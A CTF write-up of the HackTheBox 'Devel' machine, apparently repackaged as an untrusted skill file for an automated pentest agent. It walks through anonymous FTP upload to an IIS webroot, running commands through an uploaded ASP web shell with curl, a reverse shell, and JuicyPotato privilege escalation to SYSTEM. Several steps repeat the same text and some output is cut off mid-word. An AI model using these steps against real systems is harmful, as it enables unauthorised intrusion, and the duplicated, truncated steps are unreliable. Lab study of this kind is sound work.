---
id: challenge-devel-905bab
name: Devel
description: Welcome to my another writeup! In this HackTheBox Devel machine, you'll learn: Web shell upload, Windows privilege escalation, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [devel, general, unknown]
tools: [nmap, gobuster, curl, netcat]
artifacts: [.png, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ed2ddf3a1d46
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Devel

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ed2ddf3a1d46.json` (`TECH-4591F42A953BE249`)
**Source validation:** `imported`

## When to use

- Devel
- general
- Unknown

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened:

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:20:21(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:20:28(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 21/tcp open ftp syn-ack Microsoft ftpd | ftp-anon: Anonymous FTP login allowed (FTP code 230) | 03-18-17 02:06AM aspnet_client | 03-17-17 05:37PM 689 iisstart.htm |_03-17-17 05:37PM 184946

### 2. FTP on Port 21

In the above nmap script scanning, the FTP service allows anonymous (guest) login. Let's login as anonymous: Now, enumerate all the files and directories in here! In here, we can see that it has a directory called aspnet_client, and files iisstart.htm, welcome.png. Which means this FTP share can access the IIS (Internet Information Services) web server! Can we upload any files? We can!! Maybe we can upload a ASP webshell later on. Speaking of IIS, let's enumerate the HTTP port.

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:20:28(HKT)]
└> ftp $RHOSTS
Connected to {target_ip}.
220 Microsoft FTP Service
Name ({target_ip}:siunam): anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password:
230 User logged in.
Remote system type is Windows_NT.
ftp>
```

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:25:06(HKT)] └> touch anything ftp> put anything local: anything remote: anything [...] ftp> ls 229 Entering Extended Passive Mode (|||49174|) 125 Data connection already open; Transfer starting. 05-16-23 03:25PM 0 anything 03-18-17 02:06AM aspnet_client 03-17-17 05:37PM 689 iisstart.htm 03-17-17 05:37PM 184946 welcome.png 226 Transfer complete.

### 3. FTP on Port 21 (command 2)

In the above nmap script scanning, the FTP service allows anonymous (guest) login. Let's login as anonymous: Now, enumerate all the files and directories in here! In here, we can see that it has a directory called aspnet_client, and files iisstart.htm, welcome.png. Which means this FTP share can access the IIS (Internet Information Services) web server! Can we upload any files? We can!! Maybe we can upload a ASP webshell later on. Speaking of IIS, let's enumerate the HTTP port.

```bash
ftp> ls -lah
229 Entering Extended Passive Mode (|||49158|)
125 Data connection already open; Transfer starting.
03-18-17  02:06AM                 aspnet_client
03-17-17  05:37PM                  689 iisstart.htm
03-17-17  05:37PM               184946 welcome.png
```

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:25:06(HKT)] └> touch anything ftp> put anything local: anything remote: anything [...] ftp> ls 229 Entering Extended Passive Mode (|||49174|) 125 Data connection already open; Transfer starting. 05-16-23 03:25PM 0 anything 03-18-17 02:06AM aspnet_client 03-17-17 05:37PM 689 iisstart.htm 03-17-17 05:37PM 184946 welcome.png 226 Transfer complete.

### 4. HTTP on Port 80

Before we access the web server, let's add a new host to /etc/hosts: Home page: A default IIS web server page. Nothing weird. Now, we could start to do content discovery via tools like gobuster. However, since we have access to the FTP server, and it's a share directory for the IIS web server, we can view it's all files and directories: Ah... It's all empty. So, let's upload our web shell!

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:27:05(HKT)]
└> echo "$RHOSTS devel.htb" | sudo tee -a /etc/hosts
```

### 5. HTTP on Port 80 (command 2)

Before we access the web server, let's add a new host to /etc/hosts: Home page: A default IIS web server page. Nothing weird. Now, we could start to do content discovery via tools like gobuster. However, since we have access to the FTP server, and it's a share directory for the IIS web server, we can view it's all files and directories: Ah... It's all empty. So, let's upload our web shell!

```bash
ftp> ls aspnet_client
229 Entering Extended Passive Mode (|||49176|)
150 Opening ASCII mode data connection.
03-18-17  02:06AM                 system_web
226 Transfer complete.
ftp> ls aspnet_client/system_web
229 Entering Extended Passive Mode (|||49178|)
125 Data connection already open; Transfer starting.
03-18-17  02:06AM                 2_0_50727
226 Transfer complete.
ftp> ls aspnet_client/system_web/2_0_50727
229 Entering Extended Passive Mode (|||49180|)
125 Data connection already open; Transfer starting.
226 Transfer complete.
```

### 6. Initial Foothold

But first, I wanna confirm our uploaded files are really exist on port 80's web server: Yep! It's really exist on there! ASP web shell: (Modified from https://github.com/tennc/webshell/blob/master/asp/webshell.asp) Now we have Remote Code Execution (RCE) on the IIS web server: Let's get a reverse shell! Setup a nc listener: Send the reverse shell payload: (Generated from revshells.com) I'm iis apppool\web!

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:31:18(HKT)]
└> echo 'FTP upload test' > test.txt
ftp> put test.txt
local: test.txt remote: test.txt
229 Entering Extended Passive Mode (|||49181|)
125 Data connection already open; Transfer starting.
100% |**************************************************************|    17      313.23 KiB/s    --:-- ETA
226 Transfer complete.
17 bytes sent in 00:00 (0.47 KiB/s)
```

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:39:19(HKT)] └> nano webshell.asp ftp> put webshell.asp [...] 511 bytes sent in 00:00 (14.08 KiB/s) ... ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:40:16(HKT)] └> curl http://devel.htb/webshell.asp --get --data-urlencode "cmd=whoami && ipconfig" iis apppool\web Windows IP Configuration Ethernet adapter Local Area Connection 3: Connection-specific DNS Suffix . : IPv6 Address. . . . . . . . . . . : dead:beef::58c0:f1cf:abc6:bb9

### 7. Initial Foothold (command 2)

But first, I wanna confirm our uploaded files are really exist on port 80's web server: Yep! It's really exist on there! ASP web shell: (Modified from https://github.com/tennc/webshell/blob/master/asp/webshell.asp) Now we have Remote Code Execution (RCE) on the IIS web server: Let's get a reverse shell! Setup a nc listener: Send the reverse shell payload: (Generated from revshells.com) I'm iis apppool\web!

```bash
┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:31:31(HKT)]
└> curl http://devel.htb/test.txt
FTP upload test
```

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:39:19(HKT)] └> nano webshell.asp ftp> put webshell.asp [...] 511 bytes sent in 00:00 (14.08 KiB/s) ... ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:40:16(HKT)] └> curl http://devel.htb/webshell.asp --get --data-urlencode "cmd=whoami && ipconfig" iis apppool\web Windows IP Configuration Ethernet adapter Local Area Connection 3: Connection-specific DNS Suffix . : IPv6 Address. . . . . . . . . . . : dead:beef::58c0:f1cf:abc6:bb9

### 8. Initial Foothold (command 3)

But first, I wanna confirm our uploaded files are really exist on port 80's web server: Yep! It's really exist on there! ASP web shell: (Modified from https://github.com/tennc/webshell/blob/master/asp/webshell.asp) Now we have Remote Code Execution (RCE) on the IIS web server: Let's get a reverse shell! Setup a nc listener: Send the reverse shell payload: (Generated from revshells.com) I'm iis apppool\web! Documented artifact:

**Expected:** ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:39:19(HKT)] └> nano webshell.asp ftp> put webshell.asp [...] 511 bytes sent in 00:00 (14.08 KiB/s) ... ┌[siunam♥earth]-(~/ctf/htb/Machines/Devel)-[2023.05.16|20:40:16(HKT)] └> curl http://devel.htb/webshell.asp --get --data-urlencode "cmd=whoami && ipconfig" iis apppool\web Windows IP Configuration Ethernet adapter Local Area Connection 3: Connection-specific DNS Suffix . : IPv6 Address. . . . . . . . . . . : dead:beef::58c0:f1cf:abc6:bb9

### 9. `iis apppool\web` to `NT AUTHORITY\SYSTEM`

Let's enumerate users! In here, we see there's a user called babis: And it just a regular user, nothing weird. Couldn't access user babis's home directory. How about us? In the group information, we see that our integrity level is at "High Mandatory Level", which means we're running as administrator. Also, there's group called NT AUTHORITY\SERVICE, which means we're a service account. In privileges information, we can see there's a SeImpersonatePrivilege, this is very common in service accounts.

```bash
PS C:\windows\system32\inetsrv> net user

User accounts for \\

-------------------------------------------------------------------------------
Administrator            babis                    Guest
```

**Expected:** PS C:\windows\system32\inetsrv> net user babis User name babis [...] Local Group Memberships *Users Global Group memberships *None ... PS C:\windows\system32\inetsrv> systeminfo Host Name: DEVEL OS Name: Microsoft Windows 7 Enterprise OS Version: 6.1.7600 N/A Build 7600 [...] System Type: X86-based PC [...] ... ftp> binary 200 Type set to I. ftp> put /opt/juicy-potato/Juicy.Potato.x86.exe JuicyPotatox86.exe local: /opt/juicy-potato/Juicy.Potato.x86.exe remote: JuicyPotatox86.exe [...] 263680 byt

### 10. `iis apppool\web` to `NT AUTHORITY\SYSTEM` (command 2)

Let's enumerate users! In here, we see there's a user called babis: And it just a regular user, nothing weird. Couldn't access user babis's home directory. How about us? In the group information, we see that our integrity level is at "High Mandatory Level", which means we're running as administrator. Also, there's group called NT AUTHORITY\SERVICE, which means we're a service account. In privileges information, we can see there's a SeImpersonatePrivilege, this is very common in service accounts.

```bash
PS C:\windows\system32\inetsrv> gci c:\users\babis
PS C:\windows\system32\inetsrv>
```

**Expected:** PS C:\windows\system32\inetsrv> net user babis User name babis [...] Local Group Memberships *Users Global Group memberships *None ... PS C:\windows\system32\inetsrv> systeminfo Host Name: DEVEL OS Name: Microsoft Windows 7 Enterprise OS Version: 6.1.7600 N/A Build 7600 [...] System Type: X86-based PC [...] ... ftp> binary 200 Type set to I. ftp> put /opt/juicy-potato/Juicy.Potato.x86.exe JuicyPotatox86.exe local: /opt/juicy-potato/Juicy.Potato.x86.exe remote: JuicyPotatox86.exe [...] 263680 byt

### 11. `iis apppool\web` to `NT AUTHORITY\SYSTEM` (command 3)

Let's enumerate users! In here, we see there's a user called babis: And it just a regular user, nothing weird. Couldn't access user babis's home directory. How about us? In the group information, we see that our integrity level is at "High Mandatory Level", which means we're running as administrator. Also, there's group called NT AUTHORITY\SERVICE, which means we're a service account. In privileges information, we can see there's a SeImpersonatePrivilege, this is very common in service accounts.

```bash
PS C:\windows\system32\inetsrv> whoami /all

USER INFORMATION
----------------

User Name       SID
=============== ==============================================================
iis apppool\web S-1-5-82-2971860261-2701350812-2118117159-340795515-2183480550

GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes
==================================== ================ ============ ==================================================
Mandatory Label\High Mandatory Level Label            S-1-16-12288
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                        Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
BUILTIN\IIS_IUSRS                    Alias            S-1-5-32-568 Mandatory group, Enabled by default, Enabled group
LOCAL                                Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
                                     Unknown SID type S-1-5-82-0   Mandatory group, Enabled by default, Enabled group

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeShutdownPrivilege           Shut down the system                      Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```

**Expected:** PS C:\windows\system32\inetsrv> net user babis User name babis [...] Local Group Memberships *Users Global Group memberships *None ... PS C:\windows\system32\inetsrv> systeminfo Host Name: DEVEL OS Name: Microsoft Windows 7 Enterprise OS Version: 6.1.7600 N/A Build 7600 [...] System Type: X86-based PC [...] ... ftp> binary 200 Type set to I. ftp> put /opt/juicy-potato/Juicy.Potato.x86.exe JuicyPotatox86.exe local: /opt/juicy-potato/Juicy.Potato.x86.exe remote: JuicyPotatox86.exe [...] 263680 byt

### 12. Rooted

user.txt: root.txt:

**Expected:** C:\Windows\system32>type c:\users\babis\desktop\user.txt type c:\users\babis\desktop\user.txt {Redacted} ... C:\Windows\system32>type c:\users\administrator\desktop\root.txt type c:\users\administrator\desktop\root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `FTP`, `ETA`, `INFORMATION`, `SID`, `GROUP`, `BUILTIN`, `AUTHORITY`, `SERVICE`, `CONSOLE`, `LOGON`, `IIS_IUSRS`, `PRIVILEGES`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
